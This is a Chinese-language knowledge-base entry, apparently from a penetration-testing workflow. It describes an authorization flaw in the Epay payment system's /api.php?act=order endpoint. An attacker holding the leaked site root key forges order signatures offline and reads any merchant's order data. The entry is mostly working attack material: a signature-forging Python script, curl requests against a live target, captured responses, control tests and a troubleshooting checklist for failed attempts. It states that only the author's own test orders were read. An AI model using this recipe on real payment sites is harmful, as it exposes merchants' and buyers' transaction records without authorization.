# Epay /api.php act=order：用站点根密钥 syskey 离线派生签名，零会话按 trade_no 单键读取任意商户订单

> 归类：unauthorized / IDOR（越权读取业务对象）
> 前置条目：`epay-vendor-composer-php-version-header-syskey-disclosure`（kb id 28451）—— syskey 的取得方式（任意匿名入口加请求头 `PHP-VERSION: 70200` → `Set-Cookie: PHPSESSID=<32 位 syskey>`）
> 本条补的是「拿到 syskey 之后的下游利用」这一环，且已线上三发实测（正样本 / 阴性对照 / 证伪对照齐备）
> 边界：全程零 Cookie、未枚举、未读任何非自有单、无资金动作

## 一句话结论

Epay 系 `/api.php?act=order` 分支只做一件事：校验 `sign == md5(SYS_KEY . trade_no . SYS_KEY)`，随后执行
`SELECT * FROM pre_order WHERE trade_no='<trade_no>' limit 1`（**无 uid / pid / 商户 key 约束**）。
因此只要掌握站点根密钥 syskey，就能离线为**任意 trade_no** 造出合法签名，读回该单 13 类业务字段；
请求里不需要 pid、不需要商户 key、不需要任何会话。签名校验是真实生效的（错误 sign 被 -3 拒绝），
这不是「任意 sign 都放行」。

## 前置条件

1. 站点根密钥 syskey（32 位）。取得方式见 kb 28451；源码侧 `includes/common.php:68` → `define('SYS_KEY', $conf['syskey']);`
2. 一个存在的 19 位 trade_no（形如 `yyyyMMddHHmmss` + 5 位数字，如 `2026111207335822494`）。验证阶段用自己下的测试单即可，不必碰他人单号。
3. 零 Cookie / 零 Authorization / 零 pid / 零商户 key。
4. 直连目标：`curl --noproxy '*'`（走平台 mitm 代理会 TLS EOF 或改写响应体 → 假阴性）；串行 ≥3s。

## 源码依据（同版本源码离线核对）

```
includes/common.php:68   define('SYS_KEY', $conf['syskey']);
api.php:58               if(empty($_GET['sign']) || md5(SYS_KEY.$trade_no.SYS_KEY) !== $_GET['sign'])
                             exit(json_encode(['code'=>-3,'msg'=>'verify sign failed']));
api.php:60               $row=$DB->getRow("SELECT * FROM pre_order WHERE trade_no='{$trade_no}' limit 1");
```

第 60 行没有 uid/pid 条件，是本条「跨商户」判断的源码基础。

## 步骤 1：离线算签名（零发包）

```python
# sign_calc.py —— 纯 hashlib，不联网
import hashlib, sys
SYS_KEY = "<REDACTED>"        # 32 位站点根密钥，取自目标 pre_config.syskey
trade_no = sys.argv[1]
print(hashlib.md5((SYS_KEY + trade_no + SYS_KEY).encode()).hexdigest())
```

```bash
python3 sign_calc.py 2026XXXXXXXXXXXXXXX
```

## 步骤 2：正样本（读自己下的测试单）

```bash
curl -sS -k --noproxy '*' -A "$UA" \
  "https://pay.<target>/api.php?act=order&trade_no=<TRADE_NO>&sign=<SIGN>"
```

实测回显（HTTP/2 200 / 326B / 无 Set-Cookie）：

```json
{"code":1,"msg":"succ","trade_no":"<TRADE_NO>","out_trade_no":"BB...-a1794438346",
 "api_trade_no":null,"bill_trade_no":null,"type":"alipay","pid":1000,
 "addtime":"2026-11-12 07:33:58","endtime":null,"name":"BB...","money":"74.88",
 "param":null,"buyer":null,"status":0,"payurl":null}
```

要点：请求里**没有 pid / 没有 key / 没有 Cookie**，响应却回吐归属 `pid=1000`，且
trade_no / out_trade_no / api_trade_no / bill_trade_no / type / pid / addtime / endtime / name / money / param / buyer / status / payurl
字段齐全 ⇒ 服务端只按 trade_no 单键全库命中。

## 步骤 3：阴性对照（随机不存在的号 + 按同一公式算出的正确 sign）

```
GET /api.php?act=order&trade_no=<随机19位>&sign=<同公式算出的sign>
→ HTTP 200 / 56B   {"code":-1,"msg":"订单号不存在"}
```

无任何业务字段 ⇒ 上一步的字段回吐不是「通配回显 / 错误页把请求参数反射回来」。

## 步骤 4：证伪对照（存在的号 + 全零 sign）

```
GET /api.php?act=order&trade_no=<存在的号>&sign=00000000000000000000000000000000
→ HTTP 200 / 38B   {"code":-3,"msg":"verify sign failed"}
```

⇒ 签名校验真实生效；步骤 2 命中只能来自「syskey 公式正确」。

## 判据速查

| 观测 | 结论 |
|---|---|
| 正确 sign + 存在单号 → code=1，13 类字段齐全，且回吐未提交的归属 pid | 命中（越权读单成立） |
| 正确 sign + 随机号 → code=-1「订单号不存在」，无业务字段 | 排除通配回显 |
| 存在单号 + 全零 sign → code=-3「verify sign failed」 | 签名校验生效，非「任意放行」 |
| 请求里带不带 pid 结果一致 | 查询与 pid 无关（本条未提交 pid，仍按 trade_no 命中） |

## 失败时的常见原因（按排查顺序）

1. **sign 算错**：公式是 `md5(SYS_KEY + trade_no + SYS_KEY)`，**两侧都拼 SYS_KEY**；大小写敏感；trade_no 用字符串原样拼接（勿去前导 0、勿加引号）。
2. **syskey 不对**：取密钥时头名必须连字符 `PHP-VERSION`；下划线形态被 nginx `underscores_in_headers off` 在网关层丢弃（见 kb 28451）。
3. **单号不存在**：先用自己的测试单；epay 官方文档里的示例号（如 `2016080615134334917`）是假号，会恒回 -1。
4. **走了代理**：000 / TLS EOF / 响应体被改写。必须 `--noproxy '*'`（Python 用 `requests(trust_env=False, proxies={})`）。
5. **入口被裁剪**：先打 `GET /api.php?act=zzz`，应回 `{"code":-5,"msg":"No Act!"}` 确认 api.php 在线且 act 分发正常。

## 不可扩大的相邻分支（已判否，勿浪费发包）

- `act=orders`（api.php:86-119）只接受 `pid` + 商户 `key`（`$key !== $userrow['key']` 的强比对），**不接受** `md5(SYS_KEY.trade_no.SYS_KEY)` 这种同型签名 ⇒ 该签名无法用于批量列单，本条只能按单号点查。
- 后台 `admin_token` 的 session 段依赖 admin 口令哈希，syskey 只解掉签名层，**不构成后台沦陷**。

## 危害边界

- 已实证：掌握 syskey 的匿名者可读任意商户任意单号的 13 类字段（金额 / 外部单号 / 支付类型 / 归属 pid / 下单与结束时间 / 状态 / payurl / param）。
- 未做：未枚举 trade_no、未读任何非自有单、未调用 `act=refund` / `act=refundapi`、无资金动作。
- 复现时请只用自己的测试单；跨商户读取需明确授权。